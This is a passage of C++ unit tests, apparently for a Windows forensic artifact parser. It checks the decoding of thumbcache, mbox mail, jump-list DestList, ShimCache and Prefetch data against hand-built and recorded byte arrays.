	                                 0x0A, 0x5E, 0x8F, 0x93, 0x32, 0xE3, 0xB8, 0xA4 };
	check(thumbcacheCrc64(vistaHeader, 48, ~0ULL) == readLittleEndian<uint64_t>(vistaHeader + 48),
	      "thumbcache of Vista: header checksum as Windows wrote it");
	std::vector<uint8_t> vista(24 + 56 + identifier.size() * 2 + 2 + data.size());
	memcpy(vista.data(), "CMMM", 4);
	writeLittleEndian<uint32_t>(vista.data() + 4, 0x14);
	writeLittleEndian<uint32_t>(vista.data() + 8, 1);                   // 96 pixels
	writeLittleEndian<uint32_t>(vista.data() + 12, 24);
	writeLittleEndian<uint32_t>(vista.data() + 16, (uint32_t)vista.size());
	writeLittleEndian<uint32_t>(vista.data() + 20, 1);
	uint8_t* v = vista.data() + 24;
	memcpy(v, "CMMM", 4);
	writeLittleEndian<uint32_t>(v + 4, (uint32_t)(vista.size() - 24));
	writeLittleEndian<uint64_t>(v + 8, 0x36252BB08B2D5A7EULL);
	for (size_t i = 0; i < 3; ++i) writeLittleEndian<uint16_t>(v + 16 + 2 * i, (uint16_t)"png"[i]);
	writeLittleEndian<uint32_t>(v + 24, (uint32_t)identifier.size() * 2);
	writeLittleEndian<uint32_t>(v + 28, 2);
	writeLittleEndian<uint32_t>(v + 32, (uint32_t)data.size());
	for (size_t i = 0; i < identifier.size(); ++i) writeLittleEndian<uint16_t>(v + 56 + 2 * i, (uint16_t)identifier[i]);
	memcpy(v + 56 + identifier.size() * 2 + 2, data.data(), data.size());
	writeLittleEndian<uint64_t>(v + 40, thumbcacheDataChecksum(data.data(), data.size()));
	writeLittleEndian<uint64_t>(v + 48, thumbcacheCrc64(v, 48, ~0ULL));
	ThumbcacheFile g;
	check(decodeThumbcache(vista, g) && !g.unsupportedFormat && g.entries.size() == 1 && g.entries[0].hash == 0x36252BB08B2D5A7EULL
	      && g.entries[0].extension == L"png" && g.entries[0].identifier == identifier && g.entries[0].dataSize == 2000
	      && g.entries[0].width == 0 && g.entries[0].headerChecksumValid && g.entries[0].dataChecksumValid
	      && thumbcacheSize(g.version, g.type) == L"96",
	      "thumbcache of Vista: extension, identifier, image and both checksums at their places");
	writeLittleEndian<uint32_t>(vista.data() + 4, 0x21);   // a version nobody has seen yet
	check(decodeThumbcache(vista, g) && g.unsupportedFormat && g.entries.empty(), "thumbcache: an unknown version decoded");
	check(!cache.unsupportedFormat, "thumbcache: the Windows 10 layout declared unsupported");
}

/*! Windows 7's layout (version 0x15): first the 48 bytes of an entry of the
 *  test VM's thumbcache_256.db, whose header checksum, over its first 40
 *  bytes, is the one Windows wrote after them. Then a cache of that version
 *  built here — offsets at 12 and 16 in the file header, an entry of 48
 *  bytes, checksums at 32 and 40, no width nor height — decoded with both
 *  checksums valid, its type named by Windows 7's sizes. */
void thumbcacheWindows7() {
	const uint8_t header[48] = { 0x43, 0x4D, 0x4D, 0x4D, 0x80, 0x00, 0x00, 0x00, 0xE8, 0x4E, 0xB8, 0xF9, 0x51, 0xBC, 0x24, 0x09,
	                             0x50, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	                             0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x1D, 0xFE, 0x28, 0x91, 0x9F, 0x41, 0x8B, 0x4D };
	check(thumbcacheCrc64(header, 40, ~0ULL) == readLittleEndian<uint64_t>(header + 40),
	      "thumbcache: Windows 7 header checksum as Windows wrote it");
	const std::wstring identifier = L"a5c4cc8a55cc40e9";
	std::vector<uint8_t> data(1500);
	for (size_t i = 0; i < data.size(); ++i) data[i] = (uint8_t)(i * 11 + 5);
	data[0] = 'B';
	data[1] = 'M';
	std::vector<uint8_t> file(24 + 48 + identifier.size() * 2 + data.size());
	memcpy(file.data(), "CMMM", 4);
	writeLittleEndian<uint32_t>(file.data() + 4, 0x15);
	writeLittleEndian<uint32_t>(file.data() + 8, 1);                      // 96 pixels on Windows 7
	writeLittleEndian<uint32_t>(file.data() + 12, 24);                    // first entry
	writeLittleEndian<uint32_t>(file.data() + 16, (uint32_t)file.size()); // first free place
	writeLittleEndian<uint32_t>(file.data() + 20, 1);                     // entries
	uint8_t* e = file.data() + 24;
	memcpy(e, "CMMM", 4);
	writeLittleEndian<uint32_t>(e + 4, (uint32_t)(file.size() - 24));
	writeLittleEndian<uint64_t>(e + 8, 0xA5C4CC8A55CC40E9ULL);
	writeLittleEndian<uint32_t>(e + 16, (uint32_t)identifier.size() * 2);
	writeLittleEndian<uint32_t>(e + 24, (uint32_t)data.size());
	for (size_t i = 0; i < identifier.size(); ++i) writeLittleEndian<uint16_t>(e + 48 + 2 * i, (uint16_t)identifier[i]);
	memcpy(e + 48 + identifier.size() * 2, data.data(), data.size());
	writeLittleEndian<uint64_t>(e + 32, thumbcacheDataChecksum(data.data(), data.size()));
	writeLittleEndian<uint64_t>(e + 40, thumbcacheCrc64(e, 40, ~0ULL));
	ThumbcacheFile cache;
	check(decodeThumbcache(file, cache) && !cache.unsupportedFormat && cache.entries.size() == 1
	      && cache.entries[0].hash == 0xA5C4CC8A55CC40E9ULL && cache.entries[0].identifier == identifier
	      && cache.entries[0].dataSize == data.size() && cache.entries[0].width == 0 && cache.entries[0].height == 0
	      && cache.entries[0].headerChecksumValid && cache.entries[0].dataChecksumValid
	      && thumbcacheSize(cache.version, cache.type) == L"96",
	      "thumbcache: a Windows 7 entry decoded, both checksums valid, its size named as Windows 7 numbers them");
	std::vector<uint8_t> later = file;
	writeLittleEndian<uint32_t>(later.data() + 4, 0x20);   // the same bytes read as Windows 10's
	ThumbcacheFile other;
	check(decodeThumbcache(later, other) && (other.entries.empty() || !other.entries[0].headerChecksumValid),
	      "thumbcache: a Windows 7 entry read with Windows 10's layout and found valid");
}

/*! Thunderbird's mail: an mbox of two messages written here, decoded. What a
 *  sender controls is all there: encoded words (B and Q), a quoted-printable
 *  body, a base64 attachment with an RFC 2231 name, a nested multipart, a
 *  multipart without its boundary, a ">From" line in a body, a Date with its
 *  offset. The VM cycle confronts the real thing with Python's mailbox. */
void mboxMail() {
	check(decodeEncodedWords("=?UTF-8?B?VMOpbW9pbg==?= =?ISO-8859-1?Q?caf=E9_cr=E8me?= fin") == L"T\u00e9moincaf\u00e9 cr\u00e8me fin",
	      "mail: encoded words B and Q, the space between two of them dropped");
	FILETIME t{};
	check(parseMailDate("Wed, 07 Oct 2026 21:05:09 +0200", t) && timeToIso8601Utc(t) == L"2026-10-07T19:05:09.0000000Z",
	      "mail: a Date with its offset, in UTC");
	check(!parseMailDate("not a date", t), "mail: a Date that is none refused");
	const std::string first =
		"From - Wed Oct 07 19:05:09 2026\r\n"
		"From: =?UTF-8?Q?T=C3=A9moin?= <temoin@wac-test.invalid>\r\n"
		"To: WAC <wac@wac-test.invalid>\r\n"
		"Subject: =?UTF-8?B?VMOpbW9pbiBXQUM=?=\r\n"
		"Date: Wed, 07 Oct 2026 19:05:09 +0000\r\n"
		"Message-ID: <one@wac-test.invalid>\r\n"
		"Content-Type: multipart/mixed; boundary=\"outer\"\r\n\r\n"
		"--outer\r\n"
		"Content-Type: multipart/alternative; boundary=inner\r\n\r\n"
		"--inner\r\nContent-Type: text/plain; charset=UTF-8\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n"
		"Corps du t=C3=A9moin, ligne =\r\ncoup=C3=A9e\r\n"
		"--inner\r\nContent-Type: text/html\r\n\r\n<p>t</p>\r\n--inner--\r\n"
		"--outer\r\nContent-Type: application/octet-stream\r\nContent-Transfer-Encoding: base64\r\n"
		"Content-Disposition: attachment; filename*=UTF-8''r%C3%A9sum%C3%A9.bin\r\n\r\nV0FD\r\n"
		"--outer--\r\n\r\n";
	const std::string second =
		"From - Wed Oct 07 19:06:00 2026\r\n"
		"Subject: plain\r\nContent-Type: multipart/mixed\r\n\r\n"   // no boundary: no part read, no failure
		">From the start of a line\r\n";
	const std::filesystem::path box = std::filesystem::temp_directory_path() / "wac-mbox-test";
	{ std::ofstream(box, std::ios::binary) << first << second; }
	std::vector<MimeMessage> messages;
	size_t skipped = 0;
	const bool read = forEachMboxMessage(box.wstring(), [&](MimeMessage& m) { messages.push_back(m); }, skipped);
	check(read && messages.size() == 2 && skipped == 0, "mail: an mbox of two messages split at its From lines");
	if (messages.size() == 2) {
		const MimeMessage& m = messages[0];
		check(m.subject == L"T\u00e9moin WAC" && m.from == L"T\u00e9moin <temoin@wac-test.invalid>" && m.messageId == L"<one@wac-test.invalid>"
		      && timeToIso8601Utc(m.dateUtc) == L"2026-10-07T19:05:09.0000000Z", "mail: headers decoded");
		// The line break before a boundary belongs to the boundary (RFC 2046 §5.1.1), not to the part.
		check(m.body == L"Corps du t\u00e9moin, ligne coup\u00e9e" && std::string(m.html.begin(), m.html.end()) == "<p>t</p>",
		      "mail: quoted-printable body with a soft break, and the HTML part, out of a nested multipart");
		check(m.attachments.size() == 1 && m.attachments[0].fileName == L"r\u00e9sum\u00e9.bin"
		      && std::string(m.attachments[0].data.begin(), m.attachments[0].data.end()) == "WAC",
		      "mail: a base64 attachment with its RFC 2231 name");
		check(messages[1].subject == L"plain" && messages[1].attachments.empty() && messages[0].offset == first.find('\n') + 1,
		      "mail: a multipart without boundary read without parts; the offset after the From line");
	}
	std::error_code ec;
	std::filesystem::remove(box, ec);
	const std::filesystem::path other = std::filesystem::temp_directory_path() / "wac-not-mbox";
	{ std::ofstream(other, std::ios::binary) << "SQLite format 3"; }
	size_t none = 0;
	check(!forEachMboxMessage(other.wstring(), [](MimeMessage&) {}, none), "mail: a file that is not an mbox refused");
	std::filesystem::remove(other, ec);
}

} // namespace

/*! A DestList of a version without decoder, presented to the decoder: 5 and
 *  7, which nobody has seen, with one entry announced — declared unsupported,
 *  no entry read; 6, the version of Windows 11, is read. */
void destListVersion() {
	std::vector<uint8_t> stream(32 + 130 + 8, 0);
	writeLittleEndian<uint32_t>(stream.data() + 4, 1);     // one entry announced
	for (uint32_t version : { 5u, 7u, 2u }) {
		writeLittleEndian<uint32_t>(stream.data(), version);
		const DestFileDirectory list(stream.data(), stream.size());
		check(list.unsupportedFormat && list.destfiles.empty() && list.formatVersion == (int)version,
		      "jump list: a DestList version without decoder read, or not declared unsupported");
	}
	writeLittleEndian<uint32_t>(stream.data(), 6);
	const DestFileDirectory eleven(stream.data(), stream.size());
	check(!eleven.unsupportedFormat && eleven.destfiles.size() == 1, "jump list: the DestList version of Windows 11 not read");
}

/*! ShimCache of Windows 7 (0xBADC0FEE), 64-bit and 32-bit layouts, as the
 *  format lays them out: two entries, their paths stored after the table. */
std::vector<BYTE> windows7Cache(bool wide, bool lyingOffset) {
	const size_t header = 0x80, entry = wide ? 48 : 32;
	const std::wstring paths[2] = { L"\\??\\C:\\Windows\\a.exe", L"\\??\\C:\\b.dll" };
	std::vector<BYTE> v(header + 2 * entry, 0);
	const uint32_t magic = 0xBADC0FEE, count = 2;
	memcpy(v.data(), &magic, 4);
	memcpy(v.data() + 4, &count, 4);
	for (int i = 0; i < 2; ++i) {
		BYTE* e = v.data() + header + i * entry;
		const uint16_t length = (uint16_t)(paths[i].size() * 2);
		const uint64_t offset = v.size() + (lyingOffset && i == 1 ? 4096 : 0);
		memcpy(e, &length, 2);
		memcpy(e + 2, &length, 2);
		if (wide) memcpy(e + 8, &offset, 8); else { const uint32_t o = (uint32_t)offset; memcpy(e + 4, &o, 4); }
		const uint64_t modified = 0x01D8A0A0B0C0D0E0ULL + i;
		memcpy(e + (wide ? 16 : 8), &modified, 8);
		const size_t at = v.size();
		v.resize(at + length);
		memcpy(v.data() + at, paths[i].data(), length);
	}
	return v;
}

void shimcacheWindows7() {
	for (const bool wide : { true, false }) {
		Shimcaches s;
		check(s.parse(windows7Cache(wide, false)) == S_OK && s.shimcaches.size() == 2
		      && s.shimcaches[0].path == L"\\??\\C:\\Windows\\a.exe" && s.shimcaches[1].path == L"\\??\\C:\\b.dll"
		      && s.shimcaches[1].position == 1 && !s.shimcaches[0].lastModificationUtc.empty(),
		      wide ? "ShimCache of Windows 7, 64-bit: paths, order, dates" : "ShimCache of Windows 7, 32-bit: paths, order, dates");
	}
	Shimcaches lying;
	check(lying.parse(windows7Cache(true, true)) == S_OK && lying.shimcaches.size() == 1,
	      "ShimCache of Windows 7: a path beyond the value read");
	std::vector<BYTE> outside = windows7Cache(true, false);
	outside[0x80 + 9] = 0xFF;                                       // the first path beyond the value, in both readings
	Shimcaches none;
	check(none.parse(outside) == ERROR_INVALID_DATA && none.shimcaches.empty(), "ShimCache of Windows 7: a layout guessed");
	const std::vector<BYTE> whole = windows7Cache(true, false);
	Shimcaches cut;
	check(cut.parse(std::vector<BYTE>(whole.begin(), whole.begin() + 0x40)) == ERROR_INVALID_DATA,
	      "ShimCache of Windows 7: a value shorter than its header read");
}

/*! ShimCache of Vista (0xBADC0FFE): three real entries of the Vista VM's
 *  value (SP2 x86), their paths moved next to them — as Windows stores
 *  them, the first entry's last. Paths and dates as dissect.target reads
 *  them. Server 2003 writes the same magic (shimcacheServer2003). */
void shimcacheVista() {
	const std::vector<BYTE> value = {
		0xFE, 0x0F, 0xDC, 0xBA, 0x03, 0x00, 0x00, 0x00, 0x46, 0x00, 0x48, 0x00, 0xE4, 0x00, 0x00, 0x00,
		0x04, 0x41, 0x3D, 0xCB, 0xD4, 0x5B, 0xC8, 0x01, 0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x48, 0x00, 0x4A, 0x00, 0x9A, 0x00, 0x00, 0x00, 0x60, 0xCD, 0xB0, 0xA6, 0x63, 0xFE, 0xC6, 0x01,
		0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x48, 0x00, 0x4A, 0x00, 0x50, 0x00, 0x00, 0x00,
		0x10, 0x5F, 0x5D, 0xAE, 0x63, 0xFE, 0xC6, 0x01, 0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00, 0x5C, 0x00, 0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00, 0x57, 0x00,
		0x69, 0x00, 0x6E, 0x00, 0x64, 0x00, 0x6F, 0x00, 0x77, 0x00, 0x73, 0x00, 0x5C, 0x00, 0x73, 0x00,
		0x79, 0x00, 0x73, 0x00, 0x74, 0x00, 0x65, 0x00, 0x6D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00,
		0x76, 0x00, 0x65, 0x00, 0x72, 0x00, 0x63, 0x00, 0x6C, 0x00, 0x73, 0x00, 0x69, 0x00, 0x64, 0x00,
		0x2E, 0x00, 0x65, 0x00, 0x78, 0x00, 0x65, 0x00, 0x00, 0x00, 0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00,
		0x5C, 0x00, 0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x69, 0x00, 0x6E, 0x00, 0x64, 0x00,
		0x6F, 0x00, 0x77, 0x00, 0x73, 0x00, 0x5C, 0x00, 0x73, 0x00, 0x79, 0x00, 0x73, 0x00, 0x74, 0x00,
		0x65, 0x00, 0x6D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00, 0x72, 0x00, 0x75, 0x00, 0x6E, 0x00,
		0x64, 0x00, 0x6C, 0x00, 0x6C, 0x00, 0x33, 0x00, 0x32, 0x00, 0x2E, 0x00, 0x65, 0x00, 0x78, 0x00,
		0x65, 0x00, 0x00, 0x00, 0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00, 0x5C, 0x00, 0x43, 0x00, 0x3A, 0x00,
		0x5C, 0x00, 0x57, 0x00, 0x69, 0x00, 0x6E, 0x00, 0x64, 0x00, 0x6F, 0x00, 0x77, 0x00, 0x73, 0x00,
		0x5C, 0x00, 0x73, 0x00, 0x79, 0x00, 0x73, 0x00, 0x74, 0x00, 0x65, 0x00, 0x6D, 0x00, 0x33, 0x00,
		0x32, 0x00, 0x5C, 0x00, 0x4C, 0x00, 0x6F, 0x00, 0x67, 0x00, 0x6F, 0x00, 0x6E, 0x00, 0x55, 0x00,
		0x49, 0x00, 0x2E, 0x00, 0x65, 0x00, 0x78, 0x00, 0x65, 0x00, 0x00, 0x00,
	};
	const WindowsVersion examined = conf.examinedVersion;
	conf.examinedVersion = WindowsVersion{ 6002, false, false };
	Shimcaches s;
	check(s.parse(value) == S_OK && !s.unsupportedFormat && s.shimcaches.size() == 3
	      && s.shimcaches[0].path == L"\\??\\C:\\Windows\\system32\\LogonUI.exe" && s.shimcaches[0].lastModificationUtc == L"2008-01-21T02:24:48.1042692Z"
	      && s.shimcaches[1].path == L"\\??\\C:\\Windows\\system32\\rundll32.exe" && s.shimcaches[1].lastModificationUtc == L"2006-11-02T09:45:37.8460000Z"
	      && s.shimcaches[2].path == L"\\??\\C:\\Windows\\system32\\verclsid.exe" && s.shimcaches[2].lastModificationUtc == L"2006-11-02T09:45:50.7210000Z",
	      "ShimCache of Vista: paths, order and dates as dissect.target reads them");
	check(!s.shimcaches[0].fileSizeKnown, "ShimCache of Vista: its flags given as a file's size");
	conf.examinedVersion = examined;
}

/*! ShimCache of Server 2003 (0xBADC0FFE, as Vista): three real entries of
 *  the Server 2003 VM's value (Enterprise x86, build 3790), their paths
 *  moved next to them, the first entry's last. Paths and dates as
 *  dissect.target reads them; the size of WAC32.exe as the copy run there
 *  had it. The value does not tell Server 2003 from Vista: the examined
 *  version does, and without it no size is given. */
void shimcacheServer2003() {
	const std::vector<BYTE> value = {
		0xFE, 0x0F, 0xDC, 0xBA, 0x03, 0x00, 0x00, 0x00, 0x50, 0x00, 0x52, 0x00, 0xD2, 0x00, 0x00, 0x00,
		0x00, 0x60, 0xA9, 0x0F, 0xC6, 0xF2, 0xC2, 0x01, 0x00, 0xE8, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x48, 0x00, 0x4A, 0x00, 0x88, 0x00, 0x00, 0x00, 0x00, 0x60, 0xA9, 0x0F, 0xC6, 0xF2, 0xC2, 0x01,
		0x00, 0x6C, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x36, 0x00, 0x38, 0x00, 0x50, 0x00, 0x00, 0x00,
		0x80, 0xBA, 0x91, 0x9C, 0x71, 0x69, 0xDD, 0x01, 0x1F, 0x8C, 0xC7, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00, 0x5C, 0x00, 0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00, 0x77, 0x00,
		0x61, 0x00, 0x63, 0x00, 0x74, 0x00, 0x65, 0x00, 0x73, 0x00, 0x74, 0x00, 0x5C, 0x00, 0x78, 0x00,
		0x70, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x41, 0x00, 0x43, 0x00, 0x33, 0x00, 0x32, 0x00, 0x2E, 0x00,
		0x65, 0x00, 0x78, 0x00, 0x65, 0x00, 0x00, 0x00, 0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00, 0x5C, 0x00,
		0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x49, 0x00, 0x4E, 0x00, 0x44, 0x00, 0x4F, 0x00,
		0x57, 0x00, 0x53, 0x00, 0x5C, 0x00, 0x73, 0x00, 0x79, 0x00, 0x73, 0x00, 0x74, 0x00, 0x65, 0x00,
		0x6D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00, 0x73, 0x00, 0x68, 0x00, 0x75, 0x00, 0x74, 0x00,
		0x64, 0x00, 0x6F, 0x00, 0x77, 0x00, 0x6E, 0x00, 0x2E, 0x00, 0x65, 0x00, 0x78, 0x00, 0x65, 0x00,
		0x00, 0x00, 0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00, 0x5C, 0x00, 0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00,
		0x57, 0x00, 0x49, 0x00, 0x4E, 0x00, 0x44, 0x00, 0x4F, 0x00, 0x57, 0x00, 0x53, 0x00, 0x5C, 0x00,
		0x73, 0x00, 0x79, 0x00, 0x73, 0x00, 0x74, 0x00, 0x65, 0x00, 0x6D, 0x00, 0x33, 0x00, 0x32, 0x00,
		0x5C, 0x00, 0x57, 0x00, 0x42, 0x00, 0x45, 0x00, 0x4D, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x4D, 0x00,
		0x49, 0x00, 0x41, 0x00, 0x44, 0x00, 0x41, 0x00, 0x50, 0x00, 0x2E, 0x00, 0x45, 0x00, 0x58, 0x00,
		0x45, 0x00, 0x00, 0x00,
	};
	const WindowsVersion examined = conf.examinedVersion;
	conf.examinedVersion = WindowsVersion{ 3790, true, false };
	Shimcaches s;
	check(s.parse(value) == S_OK && !s.unsupportedFormat && s.shimcaches.size() == 3
	      && s.shimcaches[0].path == L"\\??\\C:\\WINDOWS\\system32\\WBEM\\WMIADAP.EXE" && s.shimcaches[0].lastModificationUtc == L"2003-03-25T12:00:00.0000000Z"
	      && s.shimcaches[1].path == L"\\??\\C:\\WINDOWS\\system32\\shutdown.exe"
	      && s.shimcaches[2].path == L"\\??\\C:\\wactest\\xp\\WAC32.exe" && s.shimcaches[2].lastModificationUtc == L"2026-10-31T19:54:17.0000000Z",
	      "ShimCache of Server 2003: paths, order and dates as dissect.target reads them");
	check(s.shimcaches.size() == 3 && s.shimcaches[0].fileSizeKnown && s.shimcaches[0].fileSize == 190464
	      && s.shimcaches[1].fileSize == 27648 && s.shimcaches[2].fileSize == 13077535,
	      "ShimCache of Server 2003: each file's size after its date (WAC32.exe's to the byte)");
	conf.examinedVersion = WindowsVersion{ 0, false, false };
	Shimcaches unread;
	check(unread.parse(value) == S_OK && unread.shimcaches.size() == 3 && !unread.shimcaches[0].fileSizeKnown,
	      "ShimCache 0xBADC0FFE without the examined version: a size given that may be Vista's flags");
	conf.examinedVersion = examined;
}

/*! ShimCache of Windows 8 ("00ts" entries): the header and first entry of
 *  the Windows 8 VM's value, as Windows wrote them — the layout of Windows
 *  8.1 under another tag, its package size 0. */
void shimcacheWindows8() {
	const std::vector<BYTE> value = {
		0x00, 0x00, 0x00, 0x00, 0xB2, 0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x8D, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
		0x11, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xA8, 0x03, 0x00, 0x00, 0x5A, 0x00, 0x00, 0x00,
		0x5A, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x83, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x11, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x11, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC4, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x30, 0x30, 0x74, 0x73, 0xB1, 0xC5, 0x4E, 0x1D, 0x70, 0x00, 0x00, 0x00, 0x58, 0x00, 0x53, 0x00,
		0x59, 0x00, 0x53, 0x00, 0x56, 0x00, 0x4F, 0x00, 0x4C, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x69, 0x00,
		0x6E, 0x00, 0x64, 0x00, 0x6F, 0x00, 0x77, 0x00, 0x73, 0x00, 0x5C, 0x00, 0x53, 0x00, 0x79, 0x00,
		0x73, 0x00, 0x74, 0x00, 0x65, 0x00, 0x6D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00, 0x53, 0x00,
		0x65, 0x00, 0x61, 0x00, 0x72, 0x00, 0x63, 0x00, 0x68, 0x00, 0x46, 0x00, 0x69, 0x00, 0x6C, 0x00,
		0x74, 0x00, 0x65, 0x00, 0x72, 0x00, 0x48, 0x00, 0x6F, 0x00, 0x73, 0x00, 0x74, 0x00, 0x2E, 0x00,
		0x65, 0x00, 0x78, 0x00, 0x65, 0x00, 0x00, 0x00, 0x43, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01,
		0xF0, 0x9C, 0x32, 0xAB, 0xDD, 0x6A, 0xCD, 0x01, 0x00, 0x00, 0x00, 0x00
	};
	Shimcaches s;
	check(s.parse(value) == S_OK && !s.unsupportedFormat && s.shimcaches.size() == 1
	      && s.shimcaches[0].path == L"SYSVOL\\Windows\\System32\\SearchFilterHost.exe"
	      && s.shimcaches[0].lastModificationUtc.compare(0, 10, L"2012-07-26") == 0,
	      "ShimCache of Windows 8: the \"00ts\" entry read, path and date");
}

/*! A Prefetch of version 17, as Windows XP wrote it on the test VM
 *  (SPOOLSV.EXE, 780 bytes): its run count, its last run, its volume and its
 *  two files as libscca reads them. */
void prefetchVersion17() {
	std::vector<BYTE> file = {
		0x11, 0x00, 0x00, 0x00, 0x53, 0x43, 0x43, 0x41, 0x0F, 0x00, 0x00, 0x00, 0x0C, 0x03, 0x00, 0x00,
		0x53, 0x00, 0x50, 0x00, 0x4F, 0x00, 0x4F, 0x00, 0x4C, 0x00, 0x53, 0x00, 0x56, 0x00, 0x2E, 0x00,
		0x45, 0x00, 0x58, 0x00, 0x45, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x0A, 0x9B, 0x19, 0x86, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x40, 0x9D, 0xF1, 0xF6, 0x00, 0x00, 0x00, 0x00, 0xA7, 0x76, 0x2F, 0x28,
		0x00, 0x00, 0x00, 0x00, 0x98, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00,
		0x02, 0x00, 0x00, 0x00, 0xD8, 0x00, 0x00, 0x00, 0xCE, 0x00, 0x00, 0x00, 0xA8, 0x01, 0x00, 0x00,
		0x01, 0x00, 0x00, 0x00, 0x64, 0x01, 0x00, 0x00, 0xBE, 0xB5, 0xD4, 0x53, 0x29, 0x5B, 0xDD, 0x01,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x01, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x32, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00,
		0x01, 0x00, 0x00, 0x00, 0x66, 0x00, 0x00, 0x00, 0x33, 0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00,
		0xFF, 0xFF, 0xFF, 0xFF, 0x00, 0x54, 0x00, 0x00, 0x0A, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0xFF, 0xFF,
		0x00, 0x90, 0x06, 0x00, 0x0A, 0x00, 0x00, 0x00, 0x5C, 0x00, 0x44, 0x00, 0x45, 0x00, 0x56, 0x00,
		0x49, 0x00, 0x43, 0x00, 0x45, 0x00, 0x5C, 0x00, 0x48, 0x00, 0x41, 0x00, 0x52, 0x00, 0x44, 0x00,
		0x44, 0x00, 0x49, 0x00, 0x53, 0x00, 0x4B, 0x00, 0x56, 0x00, 0x4F, 0x00, 0x4C, 0x00, 0x55, 0x00,
		0x4D, 0x00, 0x45, 0x00, 0x31, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x49, 0x00, 0x4E, 0x00, 0x44, 0x00,
		0x4F, 0x00, 0x57, 0x00, 0x53, 0x00, 0x5C, 0x00, 0x53, 0x00, 0x59, 0x00, 0x53, 0x00, 0x54, 0x00,
		0x45, 0x00, 0x4D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00, 0x47, 0x00, 0x44, 0x00, 0x49, 0x00,
		0x33, 0x00, 0x32, 0x00, 0x2E, 0x00, 0x44, 0x00, 0x4C, 0x00, 0x4C, 0x00, 0x00, 0x00, 0x5C, 0x00,
		0x44, 0x00, 0x45, 0x00, 0x56, 0x00, 0x49, 0x00, 0x43, 0x00, 0x45, 0x00, 0x5C, 0x00, 0x48, 0x00,
		0x41, 0x00, 0x52, 0x00, 0x44, 0x00, 0x44, 0x00, 0x49, 0x00, 0x53, 0x00, 0x4B, 0x00, 0x56, 0x00,
		0x4F, 0x00, 0x4C, 0x00, 0x55, 0x00, 0x4D, 0x00, 0x45, 0x00, 0x31, 0x00, 0x5C, 0x00, 0x57, 0x00,
		0x49, 0x00, 0x4E, 0x00, 0x44, 0x00, 0x4F, 0x00, 0x57, 0x00, 0x53, 0x00, 0x5C, 0x00, 0x53, 0x00,
		0x59, 0x00, 0x53, 0x00, 0x54, 0x00, 0x45, 0x00, 0x4D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00,
		0x57, 0x00, 0x49, 0x00, 0x4E, 0x00, 0x33, 0x00, 0x32, 0x00, 0x4B, 0x00, 0x2E, 0x00, 0x53, 0x00,
